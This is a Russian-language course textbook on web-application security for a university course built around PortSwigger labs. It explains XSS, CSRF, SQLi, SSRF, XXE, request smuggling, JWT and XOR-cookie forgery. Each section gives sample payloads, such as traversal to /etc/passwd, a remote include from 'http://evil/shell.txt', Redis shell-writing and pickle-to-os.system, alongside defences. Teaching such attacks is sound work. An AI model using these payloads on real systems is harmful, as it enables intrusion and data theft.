# Полный курс: безопасность веб-приложений

Этот документ — **единый учебник на полугодие** по курсу «Безопасность веб-приложений» (МГТУ, материалы Дениса Денисова, Александра Пискова и практик PortSwigger / Root-Me из `Zadania_dlya_praktiki.xlsx`). Здесь нет «шпаргалки в двух словах»: каждая тема объясняется так, чтобы понять **почему** уязвимость возникает, **как** её искать в Burp Suite и **что** говорить на экзамене.

Источники: все `.txt` из `_pdf/` (16 лекций), таблица практических заданий, формат экзамена из лекции 14.

---

## Как пользоваться этим документом

**Для подготовки с нуля (рекомендуемый маршрут).**
1. Если **нулевой уровень** — сначала **Приложение F** (cookie, CSRF, SQLi…), потом **Приложение E** (XSS и контексты).
2. Прочитайте **Часть VII** — пересказ всех 16 занятий подряд (это «полгода лекций» одним текстом).
3. По ходу смотрите **Части I–V** как справочник по технике (Burp, payloads, детали).
4. Отрабатывайте руки по **Части VI** и **Приложению A** (сценарии шаг за шагом).
5. Перед экзаменом — **Приложение B** (устные ответы) + чеклисты Части VI.

Объём учебника ~13 000+ слов, 10–14 часов чтения + лабы PortSwigger (ещё 40+ часов) = полный объём курса.

**Для практики.** На каждой лабе PortSwigger откройте соответствующий раздел: там есть пошаговый сценарий в Burp (Proxy → History → Repeater → Intruder). Записывайте в тетрадь: *наблюдение → гипотеза → изменение → ответ → вывод* — так же оценивают на экзамене.

**Для экзамена.** За 15–30 минут подготовки на месте: Часть VI (формат, баллы, чеклисты client/server). На практике обязателен Burp; теория — два вопроса без подготовки, практика — одна client-side и одна server-side задача (~30 баллов каждая).

**Инструменты.** Burp Suite Community (минимум), браузер с прокси `127.0.0.1:8080`, CA-сертификат Burp для HTTPS (`http://burp`). Для blind-атак — Burp Collaborator (Pro/академия) или аналог.

**Язык.** Простой русский, без телеграфных списков вместо объяснений: сначала смысл, потом техника.

**Если вы «ничего не знаете» — читайте так.** В документе не должно оставаться фраз вроде «объясните на экзамене» без расшифровки. Все такие места разобраны в **Приложении E** (XSS и контексты с нуля) и **Приложении F** (остальные темы курса с нуля: CSRF, CORS, SQLi, cookies, JWT и т.д.). Если встретили термин без объяснения — сначала Приложение F (словарь в конце), потом поиск по файлу (Ctrl+F).

---

## Карта курса (16 занятий — что где)

| № | Занятие | Раздел учебника | Практика (xlsx) |
|---|---------|-----------------|-----------------|
| 0 | Введение + Client-side #1 | Часть I (ИБ, HTTP, SOP, CORS, JSONP), начало Burp | Open redirect, 3× CORS |
| 1 | Client-side #2 | Часть II (CSRF, XSS, CSP) | CSRF, XSS лабы |
| 2 | Аутентификация #1 | Часть III (auth vs authz, cookies, сессии, JWT) | JWT ×3 |
| 3 | Аутентификация #2 | Часть III (пароли, OTP, MFA, magic links) | 2FA, password reset |
| 4 | Аутентификация #3 | Часть III (OAuth 2.0/2.1, OIDC) | OAuth ×5 |
| 5 | Аутентификация #4 | Часть III (DAC/MAC/RBAC/ABAC, IDOR, traversal) | Access control, path traversal |
| 6 | Server-side #1 | Часть IV (LFR/LFI/RFI, file upload) | Root-Me LFI/RFI, upload |
| 7 | Server-side #2 | Часть IV (XXE, XML bomb, XInclude) | XXE лабы |
| 8 | Server-side #3 | Часть IV (NoSQL, Redis/Memcached) | NoSQL ×3 |
| 9 | Server-side #4 | Часть IV (SQLi все типы) | SQLi ×8 |
| 10 | Server-side #5 | Часть IV (SSRF), Часть V (smuggling ввод) | SSRF, smuggling intro |
| 11 | Cross-Domain | Часть V (ACL, mTLS, SDC, GraphQL) | GraphQL, logic flaws |
| 12 | Other #1 | Часть V (HTTP Request Smuggling) | Smuggling лабы |
| 13 | Other #2 | Часть V (cache poisoning/deception) | Cache лабы |
| 14 | Other #3 | Часть V (race, deser, XOR oracle, prototype) | Race, deser, oracle, pollution |
| 15 | Экзамен | **Часть VI** | — |

---

# ЧАСТЬ I. Основы

## Что такое информационная безопасность

**Информационная безопасность (ИБ)** — не только «поставить антивирус», а процесс обеспечения **конфиденциальности**, **целостности** и **доступности** информации (модель **CIA**). Конфиденциальность: данные видят только те, кому положено. Целостность: данные полные и не подменены без следа. Доступность: сервис работает, когда пользователю нужен.

**Уязвимость** — недостаток в системе, позволяющий нарушить CIA. Программы пишут люди; идеально безошибочного кода не существует. Задача защиты — сделать эксплуатацию **дорогой** (время, навыки, следы), а не «надеяться, что никто не догадается».

**Классификация по месту (курс):**
- **Client-side** — вредоносный код или логика в браузере жертвы (XSS, CSRF, CORS). Часто одна жертва за раз, но масштаб через социнженерию.
- **Server-side** — ошибки на сервере (SQLi, LFI, SSRF). Обычно критичнее: затронуты все пользователи и все данные.

## Модели нарушителя, STRIDE и DREAD

Перед защитой полезно описать **кто атакует** и **что хочет**. **Модель нарушителя** — текст, диаграммы потоков данных (Data Flow), или фреймворки вроде **STRIDE** (Microsoft): Spoofing, Tampering, Repudiation, Information disclosure, Denial of service, Elevation of privilege. **OWASP Threat Modeling** — похожий процесс для веб-приложений.

**DREAD** помогает **приоритизировать** угрозы по пяти шкалам: Damage (ущерб), Reproducibility (воспроизводимость), Exploitability (сложность эксплуатации), Affected users (доля пользователей), Discoverability (легко ли найти). На экзамене достаточно знать: DREAD — не «волшебная формула», а способ сравнить риски и объяснить, почему, например, IDOR с ПДн важнее косметического open redirect.

**STRIDE по буквам для веба:** Spoofing — подмена пользователя (слабая сессия, фишинг). Tampering — изменение данных (CSRF, SQLi). Repudiation — отсутствие логов («я не отправлял этот перевод»). Information disclosure — XSS, IDOR, SSRF к metadata. Denial of service — XML bomb, HTTP flood. Elevation of privilege — IDOR admin, JWT `role:admin`, path traversal в админку. Связывая уязвимость с буквой STRIDE, вы показываете системное понимание на устном экзамене.

## Как работает веб: клиент, сервер, DNS

**Веб-приложение** — клиент-серверная система: браузер (клиент) запрашивает ресурсы по **HTTP(S)**; сервер отвечает заголовками и телом. Между ними — DNS (имя → IP), прокси, CDN, балансировщики — каждый слой может по-своему интерпретировать запрос (это важно для smuggling и cache-атак).

**DNS** переводит `example.com` в IP. Для безопасности: подмена DNS = перенаправление трафика; на экзамене чаще всплывает в контексте **DNS rebinding** при SSRF.

## URI, URL, percent-encoding, опасные схемы

**URI** (Uniform Resource Identifier) шире **URL**: идентифицирует ресурс, не всегда указывая способ доступа. **URL** — URI с протоколом и authority (`http://host:port/path`).

Структура: `scheme:authority/path?query#fragment`. Фрагмент `#...` **не отправляется** на сервер — только для JS на странице (важно для DOM XSS).

**Percent-encoding:** символы вне «безопасного» набора кодируют как `%XX`. Примеры из лекции: `%0D` (CR), `%0A` (LF), `%25` (%). Двойное кодирование (`%252e`) обходит наивные фильтры path traversal.

**Опасные схемы:**
- `javascript:alert(1)` — выполнение JS при переходе по «ссылке» в атрибутах `href`, `action`.
- `data:text/html,...` — встроенный документ без запроса к серверу; может наследовать контекст страницы.

**Почему одного запрета `<` мало (важно для XSS):** угловые скобки нужны, чтобы вставить **новый HTML-тег** (`<script>`). Но в атрибуте `href` опасность другая — адрес `javascript:alert(1)` **не содержит** `<`, и браузер выполнит код **по клику на ссылку**. Поэтому нужно **контекстное** кодирование (разные правила для текста, атрибута, ссылки). **Полное объяснение с нуля — Приложение E.**

## HTTP: методы, коды, CR/LF

HTTP — текстовый протокол: строки заканчиваются **CRLF** (`\r\n`). Пустая строка отделяет заголовки от тела.

**Методы (смысл для безопасности):**
- **GET** — по RFC не должен менять состояние, но на практике часто меняет; удобен для CSRF через `<img>`.
- **POST/PUT/DELETE** — изменение данных; должны защищаться CSRF-токеном.
- **OPTIONS** — preflight CORS.
- **HEAD** — только заголовки (разведка).
- **TRACE/CONNECT** — редко нужны; CONNECT при ошибочной настройке — туннель в сеть.

**Коды ответа:** 2xx успех; 3xx редирект (`Location`); 4xx ошибка клиента (401 не аутентифицирован, 403 запрещено, 404 нет ресурса); 5xx ошибка сервера. Разница 401/403 любят на теории.

### CRLF injection и HTTP Response Splitting (с примерами)

Если сервер **вставляет** ввод пользователя в заголовки ответа **после URL-декодирования**, последовательность `%0D%0A` разрывает заголовки.

**Пример из лекции (инъекция заголовка):**
```
GET /%0D%0AInjected:%20evil.com%0D%0A HTTP/1.1
Host: example.com
```
Ответ может содержать строку `Injected: evil.com` как отдельный заголовок.

**Response splitting:** внедрить `Content-Type`, `Content-Length`, пустую строку и **второй** фиктивный HTTP-ответ — в старых прокси/кэшах возможны подмена страницы, **session fixation** (`Set-Cookie: session=injected`), **open redirect** (`Location: http://evil.com`).

**Почему это опасно:** браузер и промежуточные узлы доверяют структуре HTTP; один лишний CRLF ломает границы сообщения.

**Защита:** не собирать заголовки из пользовательского ввода; использовать проверенные HTTP-библиотеки; в nginx — осознанно выбирать `$request_uri` vs `$uri` (практика: `$uri` нормализуется, `$request_uri` — нет).

## Same-Origin Policy (SOP)

**Origin** = схема + **DNS-имя** (не IP!) + порт. Два окна JS могут читать DOM друг друга только при совпадении origin.

**Компромиссы SOP (запомнить):**
1. Можно **отправить** cross-origin запрос (форма, картинка), но **прочитать ответ** скриптом нельзя (если нет CORS).
2. Можно **загрузить и выполнить** скрипт с чужого домена — он работает в **вашем** origin.
3. Cookie по умолчанию **прикрепляются** к cross-site запросам (если не SameSite).

## CORS: simple vs preflight, JSONP

**CORS** — механизм **разрешить** браузеру прочитать ответ с другого origin. Сервер отвечает `Access-Control-Allow-Origin` и при credentials — `Access-Control-Allow-Credentials: true`.

**Simple request:** GET/POST/HEAD, «простые» заголовки, Content-Type ∈ {form-urlencoded, multipart, text/plain}. Браузер сразу шлёт запрос; сервер может ответить ACAO.

**Preflight:** для «сложных» методов/заголовков браузер сначала шлёт **OPTIONS** с `Access-Control-Request-Method` / `Request-Headers`; только после разрешения — основной запрос.

**Типичные ошибки:** отражение любого `Origin` в ACAO + credentials; whitelist с `null`; regex без якоря `$` (поддомен evil.com.example.com).

**JSONP:** API возвращает `callback({data})`; подключается как `<script src="...?callback=fn">`. Обходит SOP, но **выполняет** данные как код → JSONP hijacking. Курс: не использовать JSONP, использовать CORS.

## Burp Suite — полный практический гайд

### Установка и прокси

1. Установить **Burp Suite Community** (или Pro).
2. **Proxy → Intercept:** для обучения включать перехват; для свободной работы — off, смотреть **HTTP history**.
3. Браузер: прокси `127.0.0.1:8080`.
4. Импорт CA: `http://burp` → CA Certificate.
5. **Proxy → Settings:** listener на 8080.

### Вкладки и назначение

| Вкладка | Зачем на курсе и экзамене |
|---------|---------------------------|
| **Proxy → Intercept** | Остановить запрос, изменить параметр/cookie, Forward |
| **HTTP history** | Главный журнал: фильтр по URL, методу, параметрам |
| **Repeater** | Повтор с правками; сравнение вкладок; Follow redirects |
| **Intruder** | Перебор: Sniper (одно поле), Battering ram, Pitchfork, Cluster bomb |
| **Decoder** | URL/Base64/hex |
| **Comparer** | Diff двух ответов (blind SQLi, IDOR) |
| **Logger** | Полный лог (новые версии) |
| **Collaborator** | OOB для blind XXE, SSRF, SQLi |
| **Sequencer** | Энтропия session id (теория) |
| **Scanner** | Pro; на экзамене обычно вручную |

### Типичный workflow (лаба и экзамен)

```
Открыть сайт через Burp → воспроизвести действие → History
→ ПКМ Send to Repeater → менять один параметр → Send
→ фиксировать: что изменил, статус, длина, ключевые заголовки
→ при переборе Send to Intruder
```

### Intercept: что править

- Query и path: `id`, `file`, `redirect`, traversal.
- Тело POST: JSON, form, CSRF-токен.
- Заголовки: `Origin`, `Referer`, `Host`, `Cookie`, `X-Forwarded-*`.
- Cookies: удаление `session`, подмена `stay-logged-in`, JWT.

### Repeater: приёмы

- Duplicate tab — A/B сравнение.
- **Follow redirects** — цепочка OAuth, open redirect.
- Смотреть **Set-Cookie**, **Location**, CORS-заголовки в ответе.

### Intruder

1. Позиции `§value§`.
2. Payload list / numbers.
3. Сортировка по длине ответа, статусу, Grep match.

### Отчёт на экзамене (шаблон из практики)

1. **Наблюдение** — какой запрос, параметр.
2. **Гипотеза** — тип уязвимости.
3. **Проверка** — изменения в Burp.
4. **Результат** — ответ сервера.
5. **Вывод** — риск и почему это уязвимость.

### PortSwigger лабы

Кнопка **Access the lab** → уникальный URL. Сохранять cookies лабы в **Project options → Sessions**. Для blind — Collaborator payload в параметре.

---

# ЧАСТЬ II. Client-Side (2 лекции)

Ниже каждая тема: **что это** | **как в браузере** | **как искать** | **атака в Burp** | **ошибки разработчиков** | **защита** | **экзамен**.

## Open Redirect

**Что это.** Параметр (`url`, `next`, `return`, `redirect`) или логика JS отправляет пользователя на **произвольный** сайт. Сам по себе кажется мелочью, но используется в цепочках: кража OAuth token, обход SSRF whitelist, фишинг «вы уже вошли, перейдите по ссылке».

**Как в браузере.** Сервер отвечает `302 Location: https://evil.com` или JS делает `location = untrustedValue`. Пользователь доверяет домену в адресной строке до клика.

**Как искать.** В History — ответы 3xx и параметры редиректа. В исходнике — `location.search`, `location.hash`, `window.location`, `location.assign`.

**Пошагово в Burp.** (1) Найти запрос с редиректом. (2) Repeater: подставить `https://evil.com`, `//evil.com`, `@evil.com` (в некоторых парсерах). (3) DOM: payload в hash `#https://evil.com` если sink читает hash без проверки. (4) Зафиксировать `Location` в ответе.

**Типичные ошибки.** Whitelist только по **подстроке** (`contains evil.com`); разрешение `//`; доверие к относительному пути `//evil.com`.

**Защита.** Жёсткий whitelist URL или только относительные пути без схемы; для DOM — не присваивать location из ввода.

**Экзамен.** Объясните цепочку: open redirect → утечка OAuth code; покажите запрос/ответ с `Location`.

## CORS misconfiguration

**Что это.** Сервер отражает атакующий `Origin` в `Access-Control-Allow-Origin` и разрешает credentials → страница на `evil.com` читает ответ API жертвы с её cookies.

**Как в браузере.** Браузер шлёт запрос с `Origin`; при разрешении отдаёт JS `response.body`. Без CORS ответ «opaque», прочитать нельзя.

**Как искать.** Любой API с cookies: добавить `Origin: https://evil.com` в Repeater.

**Пошагово в Burp.** (1) Запрос к API с cookie жертвы. (2) Добавить `Origin`. (3) Если `ACAO: https://evil.com` и `ACAC: true` — PoC на evil: `fetch(url, {credentials:'include'})`. (4) Лабы: null origin (iframe sandbox), HTTP downgrade.

**Ошибки.** `*` с credentials; regex `.*example.com`; доверие null.

**Защита.** Whitelist origins; не отражать произвольный Origin; минимум credentials.

**Экзамен.** Отличить CORS (чтение ответа) от CSRF (запрос без чтения ответа).

## JSONP hijacking

**Что это.** Endpoint `?callback=foo` возвращает `foo(secretData);` — выполняется как скрипт. Чужой сайт подключает `<script src="api?callback=steal">` после определения `function steal(d){...}`.

**Как в браузере.** SOP не блокирует загрузку скрипта; данные попадают в глобальную функцию.

**Как искать.** Параметр `callback`, `jsonp`, ответ начинается с имени функции.

**Пошагово.** Repeater: сменить callback. На evil-странице — порядок: сначала `function hijack(data){...}`, потом script src (как в лекции с Google translate API).

**Ошибки.** Секретные данные через JSONP «для удобства».

**Защита.** Отказ от JSONP; CORS + JSON + CSRF где нужно.

**Экзамен.** Почему это не XSS, а утечка данных через script tag.

## CSRF (все основные bypass)

**Что это.** Сайт атакующего заставляет браузер жертвы отправить **изменяющий** запрос на сайт, где жертва залогинена (cookies едут автоматически).

**Как в браузере.** Форма auto-submit, `img src` GET, `fetch` с credentials — жертва не видит явного действия.

**Как искать.** В History — POST/PUT смена email, пароля, роли; смотреть токен, Referer, метод.

**Пошагово в Burp.** (1) Скопировать запрос в Repeater. (2) Убрать CSRF-токен — принят? (3) Сменить POST→GET. (4) Подставить токен из **другой** сессии (не привязан к пользователю). (5) Double-submit: cookie `csrf=abc`, body `csrf=abc` с подменой. (6) Referer: удалить или `Referer: https://target.com` (обход слабой проверки). (7) Собрать HTML PoC, открыть в браузере с сессией жертвы.

| Защита | Обход (лабы) |
|--------|----------------|
| Нет защиты | Form POST / img GET |
| Токен только на POST | GET или method override |
| Токен не проверяется | Удалить поле |
| Токен не привязан к сессии | Своя сессия + свой токен |
| Double submit cookie | Подставить cookie=параметр |
| Referer check | Пустой Referer / только домен |

**Ошибки.** Полагаться только на Referer; предсказуемый токен; session id как CSRF token.

**Защита.** Случайный токен в теле, проверка на сервере; SameSite cookies; для API — custom header + CORS.

**Экзамен.** Проговорить, почему SameSite=Lax не всегда спасает (top-level POST, уязвимые GET).

## XSS: reflected, stored, DOM; контексты; sinks; CSP

**Что это, если вы не программист.** Сайт отдаёт браузеру страницу — это текст с «разметкой» HTML (заголовки, ссылки, поля). Браузер **не показывает** этот текст как в Word — он **выполняет инструкции**: «здесь ссылка», «здесь картинка». **XSS** — когда в эту разметку попадает **чужой JavaScript**, и браузер его **запускает** от имени сайта. Тогда код может читать страницу, cookie (если нет HttpOnly), отправлять запросы, подменять форму.

**Типы (запомнить три слова).**
- **Reflected (отражённый)** — вы ввели что-то в поиск/URL, сервер **сразу вставил** это в ответ. Опасная ссылка на жертву.
- **Stored (хранимый)** — ввод **сохранили** в базе (комментарий). Опасен всем, кто откроет страницу.
- **DOM-based** — сервер в ответе «чистый», но **JavaScript на странице** сам берёт данные из URL (`location.search`) и вставляет в страницу небезопасно (`document.write`).

**Контекст — главное слово курса по XSS.** «Контекст» = **в какое место HTML** попал ваш текст. Один и тот же ввод опасен по-разному:

| Контекст | Где это на странице | Чем опасен | Что делать защите (идея) |
|----------|---------------------|------------|---------------------------|
| HTML body | Текст внутри `<div>Вы искали: ВВОД</div>` | Можно вставить `<script>` | Превратить `<` в `&lt;` и т.д. |
| Атрибут в кавычках | `<input value="ВВОД">` | Закрыть кавычку, дописать `onmouseover=...` | Кодировать кавычки, всегда кавычки вокруг value |
| href / src (URL) | `<a href="ВВОД">` | Подставить `javascript:...` **без единого `<`** | Разрешать только `https://` с белого списка |
| Строка внутри JS | `<script>var x='ВВОД'</script>` | Выйти из строки: `'; alert(1)//` | Кодировать для JS-строки |
| CSS | `style="color: ВВОД"` | Утечки, иногда выход из CSS | Не вставлять пользователя в CSS |

**Полный разбор с примерами — см. Приложение E (в конце документа, перед Приложением A).** Там же пошагово: почему фильтр «запретить `<`» не спасает `href="javascript:..."` и что такое контекстное кодирование.

**Source и sink (для DOM XSS).** **Source** — откуда данные: `location.search`, `document.URL`. **Sink** — куда опасно вставляют: `innerHTML`, `document.write`, `eval`. Цепочка source→sink = DOM XSS.

**Как искать в Burp.** (1) Уникальная строка `xssprobe123` в параметре. (2) Response — есть отражение? (3) Посмотреть **вокруг** отражения: внутри тега, в кавычках, в href? (4) Подобрать payload под контекст (таблица выше). (5) DevTools → Sources — для DOM.

**Payloads по контексту (что вставлять в Repeater).**
- HTML body: `<img src=x onerror=alert(1)>`
- Атрибут: `" onfocus=alert(1) autofocus x="`
- href: `javascript:alert(1)` (фильтр `<` не поможет!)
- JS-строка: `';alert(1)//`

**CSP (Content Security Policy) — второй этаж защиты.** Заголовок ответа `Content-Security-Policy` говорит браузеру: «скрипты только с нашего домена, inline запрещён». Это **не замена** правильному encoding: если XSS уже есть, слабая CSP иногда обходится. На экзамене: «CSP усложняет эксплуатацию, но сначала нужно не пускать ввод в опасный контекст».

**Что сказать на экзамене (шаблон).** «Тип XSS: … Контекст: … В Repeater отправил … В ответе вижу … Риск: …»

---

# ЧАСТЬ III. Аутентификация (4 лекции)

## Аутентификация vs авторизация; сессии vs JWT

**Аутентификация** — «кто вы?» **Авторизация** — «что вам можно?» после идентификации.

**Session-based:** случайный `sessionid` 16–32 байта, хранится на сервере, привязан к user id. Плюс: отзыв сессии. Минус: хранилище, запрос к БД.

**JWT-based:** claims внутри токена, подпись HMAC/RSA. Плюс: stateless проверка. Минусы (курс): сложно отозвать, соблазн хранить лишнее в payload, ошибки `alg`. **Курс не рекомендует JWT как замену сессии** для классического веб-логина.

## Cookies: атрибуты, SameSite, HttpOnly, Secure, SDC

Cookie — состояние HTTP: сервер шлёт `Set-Cookie`, браузер возвращает `Cookie`.

- **HttpOnly** — JS не читает (защита от XSS-кражи сессии).
- **Secure** — только HTTPS.
- **SameSite=Strict/Lax/None** — ограничение cross-site отправки (Lax по умолчанию в современных браузерах).
- **Domain/Path** — область; широкий Domain опасен на поддоменах.

**SDC (Secret/Secure Domain Cookie):** отдельные project-cookies для кросс-сервисной аутентификации, короткий TTL; не одна сессия на все продукты. FAQ лекции 11: plain server-side API без проверки пользователя опасен; `proxy_pass` ломает проверку SDC; CORS на все API со временем даёт misconfig.

## Пароли: хеши, атаки, rate limit

Эволюция: plaintext → hash → salted → pepper → **Argon2id/bcrypt/scrypt**.

Атаки: brute-force (много паролей на один логин), **password spraying** (один пароль на много логинов), **credential stuffing** (утечки), slow brute.

Защита: rate limit по IP, ASN, username, password отдельно; CAPTCHA; не лимитировать по паре login+IP (обход распределением). Не логировать пароли.

## OTP, HOTP, TOTP, MFA, magic links, QR, push, session puzzling

**HOTP** — счётчик; **TOTP** — время ±30 с; **OTP** по SMS/email — перехват канала, флуд.

MFA bypass (лабы): перейти сразу на `/my-account` минуя 2FA; подменить user на шаге verify; race на код.

**Magic links:** случайный токен 16–32 байта, короткий TTL, одноразовость, страница подтверждения (не auto-GET из почтового превью).

**Session puzzling:** одна session-переменная для разных шагов (логин + reset) → подмена контекста. Защита: обязательное поле `step`/`context`, атомарное обновление session.

## OAuth 2.0 / 2.1 и OIDC

**OAuth** — **авторизация**: клиент получает **access_token** без пароля пользователя. **OIDC** — **аутентификация**: + **ID Token** (JWT с claims: iss, sub, aud, exp, name…).

**Authorization Code + PKCE** (2.1): редирект → code → обмен на token. Небезопасны: Implicit (token в URL), Password grant.

**Роли:** Resource Owner, Client (public/confidential), Authorization Server, Resource Server.

**Пошагово Code flow:** (1) `/authorize?client_id&redirect_uri&scope&state` (2) логин пользователя (3) redirect с `code` (4) POST `/token` с code, client_secret, code_verifier (5) access_token / refresh_token.

**Типичные уязвимости:** redirect_uri не строго equal; утечка token через open redirect; forced linking чужого social; SSRF в dynamic client registration; слабый state.

**Защита:** exact redirect_uri; PKCE; короткий TTL token; отзыв refresh; consent screen.

## Access control: DAC, MAC, RBAC, ABAC

- **DAC** — владелец объекта раздаёт права.
- **MAC** — метки секретности, политика системы.
- **RBAC** — роли.
- **ABAC** — атрибуты субъекта, ресурса, среды.

## IDOR, path traversal, broken access control

**IDOR** — прямой доступ по id без проверки прав (`?user_id=123` → чужой id).

**Burp:** свой id → чужой; сравнить тела ответов; GUID не значит безопасность без ACL.

**Path traversal:** `../../../etc/passwd`, `....//`, `%2e%2e%2f`, double encoding, null byte `%00` для обрезки расширения.

**Broken access control:** `/admin` без роли; смена метода; `?role=admin`; заголовки `X-Original-URL`.

## JWT attacks (подробно)

1. **alg:none** — убрать подпись, header `alg:none` (если сервер принимает).
2. **RS256→HS256** — подписать публичным ключом как HMAC secret.
3. **Weak key** — brute HS256 в hashcat/jwt_tool.

**Burp:** JWT Editor / jwt.io → менять `sub`, `admin` → Send. На экзамене показать три варианта и какой сработал.

---

# ЧАСТЬ IV. Server-Side (5 лекций)

## LFR, LFI, RFI

**LFR** — чтение файла как текста (`/download?file=`). **LFI** — include в PHP/шаблон → код или log poison. **RFI** — `include=http://evil/shell.txt`.

Payloads: `../../../etc/passwd`, `....//`, `..%2f`, `%252e%252e%252f`, `php://filter/convert.base64-encode/resource=index.php`.

**Burp:** Repeater на параметр file/path; смотреть содержимое / ошибки.

## File upload: pipeline

1. **Disagreed** — upload не должен существовать (WebDAV).
2. **Insecure upload** — слабая проверка ext/MIME, path traversal в имени, polyglot.
3. **Insecure processing** — ImageMagick, zip slip, XXE в docx.
4. **Insecure delivery** — отдача `.html` как inline → stored XSS.

Защита: whitelist типов; random имя; отдельный домен для файлов; `Content-Disposition: attachment`; `nosniff`; sandbox iframe для просмотра.

## XXE, XML bomb, XInclude

**XXE:** внешняя сущность `SYSTEM "file:///etc/passwd"` или OOB через Collaborator.

**XML bomb:** экспоненциальное расширение entities → DoS.

**XInclude** без DTD: `<xi:include href="file:///etc/passwd" parse="text"/>`.

Где XML: SOAP, SVG upload, DOCX, SAML, RSS.

## NoSQL injection (MongoDB)

JSON operators: `{"username":{"$ne":""},"password":{"$ne":""}}`, `$regex`, `$where` (опасно).

**Burp:** переключить body на JSON; вставить операторы; смотреть auth bypass / ошибки.

## SQLi: типы, payloads, UNION, blind, second order, prepared statements

**In-band:** error-based, UNION. **Blind:** boolean, time (`SLEEP`, `pg_sleep`). **OOB:** DNS/HTTP на Collaborator.

**UNION шаги:** ORDER BY n → UNION SELECT null,... → подставить данные из `information_schema`.

Контексты: string `'`, numeric, LIKE, ORDER BY, LIMIT.

По СУБД: MySQL `#`, `-- `, `LOAD_FILE`; PostgreSQL `::cast`; MSSQL `+` concat.

**Second order:** ввод сохраняется, используется позже в запросе — два этапа в Burp.

**Защита:** prepared statements; least privilege DB user.

## Memcached / Redis injection

CRLF в ключе: внедрить вторую команду `set`. Redis `EVAL` — инъекция в Lua → `SLAVEOF`, запись shell через `CONFIG SET dir`.

## SSRF (отдельный раздел)

**Что это.** Сервер выполняет HTTP (или другой) запрос по URL от атакующего → доступ к `127.0.0.1`, внутренней сети, `169.254.169.254` (cloud metadata).

**Где искать.** `url=`, import image, webhook, PDF, XXE, OAuth metadata URL.

**Burp.** (1) Collaborator URL — есть interaction? (2) `http://127.0.0.1/`, `http://169.254.169.254/`. (3) Blacklist bypass: IPv6 `::1`, decimal IP, redirect с allowed host на internal. (4) DNS rebinding (Root-Me).

**Защита:** whitelist хостов; блок private IP; no raw URL from user; ACL+mTLS между сервисами (лекция 10–11).

## HTTP Request Smuggling: CL.TE, TE.CL, TE.TE

**Суть.** Front и back по-разному определяют конец тела → «хвост» = начало следующего запроса.

**CL.TE пример (raw HTTP):**
```
POST / HTTP/1.1
Host: vulnerable.com
Content-Length: 6
Transfer-Encoding: chunked

0

G
```
Front считает 6 байт (`0\r\n\r\nG`); back видит chunked, заканчивает на `0`, остаток `G` — poison.

**TE.CL:** front chunked, back Content-Length: 0 — тело остаётся в буфере.

**TE.TE:** дублированный/искажённый `Transfer-Encoding` (пробелы, `xchunked`).

**Применение:** обход front ACL, отражённый XSS через чужой запрос, capture чужих запросов.

**Защита:** HTTP/2 end-to-end, отключить дубли TE, единая нормализация, не смешивать CL и TE.

---

# ЧАСТЬ V. Прочее

## Cross-domain: ACL, mTLS, SDC FAQ

Трёхуровневый **ACL** межсервисно: IP (сети), **mTLS** (клиентский сертификат), токен/JWT. Проверять пользовательскую сессию даже server-to-server (SDC + OAuth).

**mTLS:** сервер запрашивает сертификат клиента; обе стороны проверяют CA. Использование: service mesh, B2B API, Zero Trust.

Почему не «просто server API»: сервис B доверяет A полностью → компрометация A = B. SDC ограничивает ущерб одним проектом.

## DoS, amplification, business logic

**DoS:** volume (UDP/TCP flood), protocol (SYN flood), application (HTTP flood, Slowloris, Slow POST, RUDY, HTTP/2 Rapid Reset).

**Amplification:** маленький запрос → большой ответ (DNS, NTP, Memcached `stats`).

**Business logic** — не синтаксическая ошибка, а неверные **правила**. Пример из слайдов: JSON заказа — изменить `delivery_price` с 490 на 0 (итог 7990 вместо 8480), или `discount` на 8479 (итог 1 рубль), при том что `order_total` в JSON оставили старым — сервер **пересчитывает** не всё.

**Burp:** перехватить `POST /api/orders/submit`, в Repeater менять поля JSON по одному, сравнивать `payment_url` и фактическую сумму.

**Защита:** вся логика на сервере; не доверять клиентским total/discount; валидация на каждом шаге; state machine.

## Cache poisoning vs cache deception

**Poisoning:** ответ зависит от unkeyed заголовка (`X-Forwarded-Host`), кэш сохраняет отравленный ответ для других.

**Deception:** `/account/settings.css` кэшируется как статика, сервер отдаёт HTML с секретами. Суффиксы `.css`, `;x.css`, нормализация path.

## Race conditions, TOCTOU

Параллельно 20–50 одинаковых запросов (Turbo Intruder): двойное применение купона, обход лимита, повторное использование OTP. **TOCTOU** — проверка и использование не атомарны (файл, баланс).

## Deserialization: PHP, Java, Python

**PHP** `unserialize`: magic `__wakeup`, `__destruct` → RCE. Gadget chains.

**Java:** Apache Commons chains.

**Python pickle:** `__reduce__` → `os.system`.

Защита: JSON + schema; не десериализовать недоверенное; signing не панацея.

## Cryptographic oracle: XOR на stay-logged-in (полный walkthrough)

**Сценарий лабы / лекции 14.** Cookie `stay-logged-in` = XOR (повторяющийся ключ) JSON с `userid`, `isAdmin`, etc. Отдельная cookie `session` — обычная сессия.

**Критический шаг из практики курса: удалить cookie `session`.** Иначе приложение может игнорировать `stay-logged-in` и атака не сработает.

**Шаги (как «Лёха» в слайдах):**
1. Залогиниться двумя пользователями, сохранить два значения `stay-logged-in` (hex).
2. XOR двух шифротекстов = XOR двух plaintext (ключ сокращается).
3. Угадать структуру JSON (`{"userid":"12345","isAdmin":false}`) — подбор кавычек, поля `isAdmin`, значение `false` → hex `46616c7365`.
4. Вычислить ключевой блок: `cipher XOR known_plain`.
5. Сформировать новый plaintext (`isAdmin:true` или чужой userid).
6. Новый cookie = `new_plain XOR key_block` (поблочно для повторяющегося ключа).
7. Отправить запрос **без session**, только с подделанным `stay-logged-in`.

**Почему работает:** homegrown crypto; XOR с повторением ключа; два известных открытых текста дают утечку.

**Защита:** не изобретать крипто; AES-GCM; HMAC; сессии как random id на сервере.

## Prototype pollution (client/server)

**Client:** `__proto__.isAdmin=true` через merge/clone в библиотеке → DOM XSS.

**Server (Node):** pollution Object.prototype → bypass auth или RCE через `child_process`.

**Burp:** JSON `{"__proto__":{"status":200}}`, `constructor.prototype`.

## GraphQL (из лаб)

Introspection, скрытые поля, CSRF на mutation без custom header, brute-force bypass, чтение private posts.

---

# ЧАСТЬ VI. Экзамен

## Формат и баллы

- **Очно в МГТУ**, свой ноутбук, **Burp обязателен**.
- В начале: **две практические** задачи (client + server), 15–30 мин ознакомление.
- **Теория:** два вопроса по очереди к преподавателям (~20 баллов каждый), ответ без подготовки.
- Практика: ~30 + ~30 баллов. Важны **шаги и объяснения**, не только флаг.

| Блок | Баллы |
|------|-------|
| Теория 1 | 20 |
| Теория 2 | 20 |
| Практика client | 30 |
| Практика server | 30 |

